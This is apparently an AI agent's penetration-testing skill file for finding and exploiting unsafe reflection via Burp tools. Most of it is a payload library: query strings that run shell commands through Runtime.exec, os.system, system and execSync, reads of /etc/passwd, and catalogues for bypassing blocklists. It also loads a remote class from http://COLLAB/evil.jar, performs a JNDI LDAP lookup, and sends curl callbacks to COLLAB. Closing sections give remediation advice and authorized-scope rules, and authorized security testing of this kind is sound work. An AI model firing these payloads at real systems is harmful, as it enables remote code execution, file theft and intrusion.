---
skill: unsafe-reflection
name: Unsafe Reflection Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A03:2021, A08:2021]
cwe: [CWE-470, CWE-94, CWE-502]
tags: [vapt, reflection, rce, java, python, dotnet, php, ruby, node]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoints, parameter, language_hint]
outputs: [findings.json, poc/, evidence/]
---

# Unsafe Reflection

## Purpose
Detect reflection APIs invoked with attacker-controllable input —
leading to RCE via `Class.forName` (Java), `getattr` (Python),
`Activator.CreateInstance` (.NET), `call_user_func` (PHP), `constantize`
/ `send` (Ruby), `require(dynamic)` (Node), and similar. Reflection
turns "just a string" into class instantiation, method invocation,
arbitrary imports, or attribute access — a common RCE route.

## When to Use
- Any endpoint accepting a "class name", "type", "method", "function",
  "action", "handler", "plugin", "module", "template", or "view"
  parameter.
- Request bodies with `{"type": "..."}` or `{"class": "..."}` fields.
- Endpoints with `?action=`, `?handler=`, `?method=`, `?op=`,
  `?cmd=`, `?plugin=`, `?driver=`, `?filter=`.
- JSON-RPC / XML-RPC / SOAP / GraphQL with `method` / `operation`
  fields.
- Plugin / extension / module loading endpoints.
- Serialization endpoints (cross-ref `94`).
- Framework-specific: Spring (`?bean=`, `?service=`, `@Autowired`),
  Rails (`?controller=`, `?action=`), Laravel (`?handler=`),
  Django (`?view=`, `?callback=`), Express (`?middleware=`),
  ASP.NET (`?type=`, `?assembly=`).
- Template / strategy / factory patterns where name is user-controlled.
- Any "select your <X>" where X is a code-level identifier.

## Preconditions & Signals
- Parameters accepting identifiers (not values).
- Errors reveal class / method / function names.
- JSON-RPC / XML-RPC / SOAP endpoints.
- Dynamic include patterns (`?page=`, `?view=`, `?module=`).
- Plugin / extension directories exposed.
- Endpoints accepting `.` / `::` / `/` in identifiers.
- Framework indicators: Spring, Rails, Laravel, Django, .NET,
  Symfony, Express.
- Response differences based on identifier (e.g., `?action=foo` vs
  `?action=bar` produce different errors).

## Agent Workflow

### Phase 0 — Identify reflection surfaces
1. **Enumerate endpoints** via `get_proxy_history` + `get_sitemap`.
2. **Find identifier parameters** — `action`, `method`, `function`,
   `func`, `op`, `operation`, `cmd`, `command`, `handler`, `class`,
   `type`, `module`, `plugin`, `driver`, `filter`, `strategy`,
   `factory`, `view`, `template`, `page`, `controller`, `model`,
   `resource`, `service`, `bean`, `target`, `callback`, `format`,
   `parser`, `serializer`, `renderer`, `loader`, `processor`, `task`,
   `job`, `worker`, `listener`, `subscriber`, `observer`.
3. **Determine language** — via errors, `Server` header, framework
   indicators.

### Phase 1 — Fingerprint reflection model
4. **Baseline** — send invalid identifier (`?action=notexist`); note
   error format:
   - `"ClassNotFoundException: notexist"` → Java
   - `"NameError: name 'notexist' is not defined"` → Python
   - `"Type not found: notexist"` → .NET
   - `"Fatal error: Uncaught Error: Call to undefined function
     notexist()"` → PHP
   - `"NoMethodError: undefined method 'notexist'"` → Ruby
   - `"TypeError: ... is not a function"` → Node
   - `"Invalid action: notexist"` → custom (no reflection, allowlist)
5. **Enumerate valid identifiers**:
   - Response diff between valid / invalid names.
   - Error enumeration: try common names (`index`, `home`, `list`,
     `get`, `read`, `admin`, `login`, `upload`, `delete`, `exec`,
     `run`, `system`).
   - Source code read (`83` / `84`) for allowlist.

### Phase 2 — Per-language exploitation

#### Java — `Class.forName` / `Method.invoke` / `ScriptEngine`
6. **Class.forName**: `?class=java.lang.Runtime` — instantiate.
7. **Load arbitrary class**: `?class=some.existing.Class` — observe
   behaviour.
8. **Invoke method** — `?method=getRuntime&class=java.lang.Runtime`:
   - Chained invocation: `?class=java.lang.Runtime&method=getRuntime.exec&arg=id`.
9. **ScriptEngine** — `?engine=js&code=...`:
   - `?engine=js&code=java.lang.Runtime.getRuntime().exec('id')`.
10. **Template / EL injection** — cross-ref `40`.
11. **Constructor** — `?class=java.lang.ProcessBuilder&args=id`:
    - `new ProcessBuilder("id").start()`.

#### Python — `getattr` / `__import__` / `eval` / `exec`
12. **`getattr`** — `?func=os.system&arg=id`:
    - `getattr(os, 'system')('id')`.
13. **`__import__`** — `?module=os&func=system&arg=id`:
    - `__import__('os').system('id')`.
14. **`eval`** — `?expr=__import__('os').popen('id').read()`.
15. **`exec`** — `?code=import os; os.system('id')`.
16. **`importlib`** — `?module=os`.
17. **Werkzeug / Flask debug console** — if exposed:
    - `?__debugger__=yes&cmd=...&frm=0&s=SECRET`.

#### .NET — `Activator.CreateInstance` / `Type.GetType`
18. **`Type.GetType`** — `?type=System.Diagnostics.Process`.
19. **`Activator.CreateInstance`** — `?type=System.Diagnostics.Process`.
20. **`Assembly.Load`** — `?assembly=mscorlib`.
21. **`BinaryFormatter`** — cross-ref `94`.
22. **XAML / ObjectDataProvider** — cross-ref `94`.
23. **`Json.NET TypeNameHandling`** — cross-ref `94`.

#### PHP — `call_user_func` / `variable function` / `create_function`
24. **`call_user_func`** — `?func=system&arg=id`:
    - `call_user_func('system', 'id')`.
25. **`$func()`** — variable function:
    - `$fn = $_GET['fn']; $fn('id');`.
26. **`eval`** — `?code=system('id');`.
27. **`preg_replace` /e (old PHP)** — `/pattern/e` (deprecated but
    legacy).
28. **Class name** — `?class=ReflectionClass&arg=...`.

#### Ruby — `constantize` / `send` / `eval` / `public_send`
29. **`constantize`** — `?class=Kernel`.
30. **`send`** — `?method=system&arg=id`.
31. **`eval`** — `?code=system('id')`.
32. **ERB** — `?template=<%= system('id') %>`.

#### Node — `require(dynamic)` / `eval` / `Function`
33. **`require`** — `?module=child_process`:
    - `require('child_process').execSync('id')`.
34. **`eval`** — `?code=require('child_process').execSync('id')`.
35. **`Function`** — `?code=return require('child_process').execSync('id')`.
36. **`module.require`** — from a module.

#### Go — `reflect.Value` (rare, hard)
- Reflection in Go is statically typed — rarely exploitable via
  string input.

#### Rust — `serde` reflection (rare)
- Similar; strongly typed.

### Phase 3 — Payload crafting

**Blocklist bypass** — if certain classes/functions are blocked:
- Case: `System.Diagnostics.Process` vs `system.diagnostics.process`
- Slashes: `java/lang/Runtime` vs `java.lang.Runtime`
- Unicode: `ｊava.lang.Runtime` (fullwidth)
- Array: `java.lang.Runtime[]` — some filters block `Runtime` but not
  arrays
- Whitespace: `java.lang.Runtime ` (trailing)
- Null: `java.lang.Runtime\x00`
- Reflection chains: `java.lang.Runtime` blocked → use
  `java.lang.ProcessBuilder` → `java.lang.ProcessBuilder.start()`
- Classloader: `java.lang.ClassLoader` → load custom class
- MVEL / SpEL: cross-ref `40`

**Load remote class (Java)**
```java
// If URLClassLoader reachable
new URLClassLoader(new URL[]{new URL("http://COLLAB/evil.jar")}).loadClass("Evil").newInstance();
```

**Template / strategy abuse**
```
?handler=__construct
?handler=__destruct
?method=exec
?method=system
?method=passthru
?method=shell_exec
?method=eval
?method=assert
?method=popen
?method=proc_open
?method=call_user_func
?method=include
?method=require
```

**Chain reflection to file read**
```
?class=java.io.FileInputStream&args=/etc/passwd
?class=java.nio.file.Files&method=readAllBytes&args=/etc/passwd
?func=file_get_contents&arg=/etc/passwd
```

**Chain reflection to RCE**
```
?class=java.lang.Runtime&method=getRuntime.exec&arg=id
?func=system&arg=id
?func=exec&arg=id
?func=shell_exec&arg=id
?func=passthru&arg=id
?func=os.system&arg=id
```

**Chain reflection to file write**
```
?class=java.io.FileOutputStream&args=/tmp/x&data=...
?func=file_put_contents&arg=/tmp/x&data=...
```

**Chain reflection to arbitrary code**
```
?engine=js&code=java.lang.Runtime.getRuntime().exec('id')
?engine=javascript&code=require('child_process').execSync('id')
?expr=__import__('os').popen('id').read()
?code=import os; os.system('id')
```

### Phase 4 — Confirm + chain

1. Confirm the reflection surface exists (error fingerprint).
2. Confirm attacker can invoke arbitrary classes / functions.
3. Confirm code execution via `id` / OOB.
4. Assess impact (privilege, data, lateral movement).
5. Consolidate with `95-remote-code-execution` if RCE confirmed.

## Payload Library

**Java — `Class.forName` + `Method.invoke`**
```
?class=java.lang.Runtime
?class=java.lang.Runtime&method=getRuntime
?class=java.lang.Runtime&method=getRuntime.exec&arg=id
?class=java.lang.ProcessBuilder&args=id
?class=java.lang.Runtime&method=exec&arg=id
```

**Java — `ScriptEngine`**
```
?engine=js&code=java.lang.Runtime.getRuntime().exec('id')
?engine=javascript&code=java.lang.Runtime.getRuntime().exec('id')
?engine=nashorn&code=java.lang.Runtime.getRuntime().exec('id')
```

**Java — classloader**
```
?class=java.lang.ClassLoader
?class=java.net.URLClassLoader
?class=java.lang.Runtime&method=getRuntime.exec&arg=curl http://COLLAB/x
```

**Java — `ProcessBuilder`**
```
?class=java.lang.ProcessBuilder&args=id
?class=java.lang.ProcessBuilder&args=/bin/sh,-c,id
```

**Java — `InitialContext` (JNDI)**
```
?class=javax.naming.InitialContext&method=lookup&arg=ldap://COLLAB/x
```
(Cross-ref `38` for JNDI / Log4Shell.)

**Python — `getattr` / `__import__` / `eval`**
```
?func=os.system&arg=id
?func=os.popen&arg=id
?func=subprocess.check_output&arg=id
?func=__import__('os').system&arg=id
?expr=__import__('os').popen('id').read()
?code=import os; os.system('id')
?module=os&func=system&arg=id
?module=subprocess&func=check_output&args=['id']
```

**Python — pickle / Flask debug**
```
?__debugger__=yes&cmd=print(open('/etc/passwd').read())&frm=0&s=<secret>
```

**.NET — `Type.GetType` / `Activator`**
```
?type=System.Diagnostics.Process
?type=System.Diagnostics.Process&method=Start&args=cmd,/c,id
?type=System.Reflection.Assembly&method=Load
```

**.NET — JSON.Net TypeNameHandling**
```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {"$type": "System.Collections.ArrayList, mscorlib", "$values": ["cmd", "/c", "id"]},
  "ObjectInstance": {"$type": "System.Diagnostics.Process, System"}
}
```

**PHP — `call_user_func` / variable function**
```
?func=system&arg=id
?func=exec&arg=id
?func=shell_exec&arg=id
?func=passthru&arg=id
?func=popen&arg=id
?func=eval&arg=system('id');
?func=assert&arg=system('id');
?fn=system&arg=id
?callback=system&arg=id
?handler=system&arg=id
```

**PHP — file functions**
```
?func=file_get_contents&arg=/etc/passwd
?func=readfile&arg=/etc/passwd
?func=file_put_contents&arg=/tmp/x&data=...
```

**PHP — include-style**
```
?func=include&arg=/tmp/shell.php
?func=require&arg=/tmp/shell.php
```

**Ruby — `constantize` / `send` / `eval`**
```
?class=Kernel
?method=system&arg=id
?method=eval&arg=system('id')
?code=system('id')
?template=<%= system('id') %>
?func=system&arg=id
```

**Node — `require(dynamic)`**
```
?module=child_process
?module=child_process&func=execSync&arg=id
?code=require('child_process').execSync('id')
?code=return require('child_process').execSync('id')
?fn=execSync&arg=id
```

**Node — `Function` / `eval`**
```
?code=eval(require('child_process').execSync('id'))
?expr=require('child_process').execSync('id').toString()
```

**Blocklist bypass — Java class path**
```
java/lang/Runtime
java.lang.Runtime[]
java.lang.Runtime\x00
java.lang.Runtime (trailing space)
java.lang.Runtime%20
java.lang.Runtime\t
ｊava.lang.Runtime        (fullwidth)
java.lang.Runtime@
```

**Blocklist bypass — Python module**
```
o.s
os.system
os.popen
__import__('os')
__builtins__.__import__('os')
builtins.__dict__['__import__']('os')
```

**Blocklist bypass — PHP function name**
```
system
System
SYSTEM
system\x00
system/
sys''tem
sys"tem
```

**Blocklist bypass — Java `Runtime` via reflection chain**
```
?class=java.lang.Class&method=forName&arg=java.lang.Runtime
?class=java.lang.Class&method=forName&arg=java.lang.ProcessBuilder
```

**Blocklist bypass — `getRuntime` via reflection**
```
?class=java.lang.Runtime&method=getRuntime
?class=java.lang.Runtime&method=getDeclaredMethod&arg=getRuntime
```

**Blocklist bypass — `exec` via reflection**
```
?class=java.lang.Runtime&method=exec&arg=id
?class=java.lang.Runtime&method=exec&args=id
```

**Output capture**
```
?class=java.lang.Runtime&method=getRuntime.exec&arg=id
→ response may contain output if reflection helper captures stdout
→ if not, use `> /tmp/x` then read via `83`
```

**OOB confirm**
```
?class=java.lang.Runtime&method=getRuntime.exec&arg=curl http://COLLAB/rce
?func=os.system&arg=curl http://COLLAB/rce
?func=system&arg=curl http://COLLAB/rce
?module=child_process&func=execSync&arg=curl http://COLLAB/rce
```

**Timing confirm**
```
?class=java.lang.Runtime&method=getRuntime.exec&arg=sleep 5
?func=os.system&arg=sleep 5
?func=system&arg=sleep 5
```

**Callback confirm (DNS)**
```
?class=java.net.URL&args=http://COLLAB/reflect
?func=os.system&arg=nslookup COLLAB
```

**Chained reflection — `Class.forName` → `newInstance` → method**
```
?class=java.lang.Runtime&method=getRuntime.exec&arg=id
```
(If app only passes class name to `Class.forName`, not `newInstance` —
rare. Most reflection-based RCE requires attacker controlling the
method name too.)

**Filter bypass — reflection via `Method` object**
```
?class=java.lang.Runtime&method=getDeclaredMethods
→ response lists methods → next request uses chosen method
```
(Requires the reflection endpoint to expose multiple methods.)

**Filter bypass — array class**
```
?class=java.lang.Runtime[]
→ Some filters check exact match "java.lang.Runtime" but miss arrays
```

**Combined — Java reflection + JNDI**
```
?class=javax.naming.InitialContext&method=lookup&arg=ldap://COLLAB/x
```
(JNDI lookup from LDAP → loads remote class → RCE.)

**Combined — .NET reflection + deserialization**
Cross-ref `94`.

## Detection & Validation
| Signal | Meaning |
|---|---|
| `ClassNotFoundException` / `Type not found` | Reflection surface exists |
| `id` output | RCE confirmed |
| OOB callback | Blind RCE confirmed |
| File read (passwd / win.ini) | File read confirmed |
| Error changes based on identifier | Reflection surface confirmed |
| `?class=X` runs method | Reflection confirmed |
| `?func=X` runs function | Reflection confirmed |
| Timing change on `sleep` | Blind RCE (weak proof) |

## False Positives
- Reflection surface exists but validates against allowlist
  (rejects arbitrary classes).
- Reflection surface exists but authz restricts to certain users.
- Response echoes identifier but doesn't execute.
- WAF blocks.
- Framework disallows reflection (`SecurityManager` / allowlist).
- Only whitelisted methods reachable (not exploitable).

## Burp MCP Hooks
- `get_proxy_history` + `get_sitemap` for reflection-style params.
- `send_http1_request` for each payload.
- `set_active_editor_contents` for Repeater.
- `send_burp_collaborator` for OOB confirm.
- `get_burp_collaborator_interactions` to confirm.
- Use Intruder via `set_active_editor_contents` to enumerate
  valid class names / methods.

## Reporting
Endpoint, param, technique (Class.forName / getattr / eval /
call_user_func / require), payload, execution proof (output / OOB),
impact (RCE / file read), CVSS. Cross-reference `95-remote-code-execution`.

## Remediation
- Allowlist identifiers; reject arbitrary class / method names.
- Do not pass user input to `Class.forName`, `getattr`, `eval`,
  `call_user_func`, `require`, `Activator.CreateInstance`.
- Use explicit dispatch tables (map of allowed names → functions).
- Use enum / enum-like for identifiers.
- Validate identifier against allowlist before use.
- Never reflect `Runtime` / `ProcessBuilder` / `system` / `exec`.
- Strip `::`, `/`, `\`, `.` in identifiers unless intentional.
- Log reflection usage.
- Run with least privilege.
- `SecurityManager` (Java, deprecated) — prefer explicit allowlist.
- Sandbox dynamic execution.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Use harmless proof (`id`, `whoami`, `hostname`, `curl COLLAB`).
- Do not run destructive commands.
- Stop at proof.
- Do not persist.
- Do not exfiltrate real secrets.
- Log every request.

## References
- OWASP: "Unsafe Reflection"
- CWE-470 / CWE-94 / CWE-502
- "Unsafe Reflection" research (CWE-470)
- Framework-specific: Spring, Rails, Laravel, Django, .NET
- PortSwigger: "Reflection-based RCE"

## Card

```markdown
---
skill: unsafe-reflection
card: true
full: full/97-unsafe-reflection.md
severity: critical
---
# Unsafe Reflection — Card

## Purpose
Reflection APIs (Class.forName, getattr, call_user_func,
Activator.CreateInstance, require) with attacker-controlled input → RCE.

## Load when
- Param accepts class / method / function / action / handler / type
- JSON-RPC / XML-RPC / SOAP `method` field
- Framework identifiers (Spring, Rails, Laravel, Django, .NET)
- Dynamic include / module / template / plugin loading

## Signals
- `ClassNotFoundException` / `NameError` / `Type not found` error
- `?action=X` differs based on X
- Framework indicators
- Response reflects identifier

## Top payloads
| Language | Payload |
|---|---|
| Java | `?class=java.lang.Runtime&method=getRuntime.exec&arg=id` |
| Java | `?class=java.lang.ProcessBuilder&args=id` |
| Python | `?func=os.system&arg=id` |
| Python | `?expr=__import__('os').popen('id').read()` |
| PHP | `?func=system&arg=id` |
| PHP | `?func=file_get_contents&arg=/etc/passwd` |
| Ruby | `?method=system&arg=id` |
| Node | `?module=child_process&func=execSync&arg=id` |
| .NET | `?type=System.Diagnostics.Process&method=Start&args=cmd,/c,id` |

## MCP tools
`send_http1_request`, `set_active_editor_contents`,
`send_burp_collaborator` (OOB), `get_burp_collaborator_interactions`.

## Confirmed when
- `id` output in response → RCE
- OOB callback → blind RCE
- File read → reflection + file read

## Load full skill for
- Per-language reflection surface enumeration
- Filter bypass catalogue
- Chained reflection techniques
- Framework-specific (Spring, Rails, etc.)

## Cross-refs
- RCE consolidator → `95`
- Deserialization → `94`
- EL injection → `40` · Code injection → `41`
- JNDI / Log4Shell → `38`
```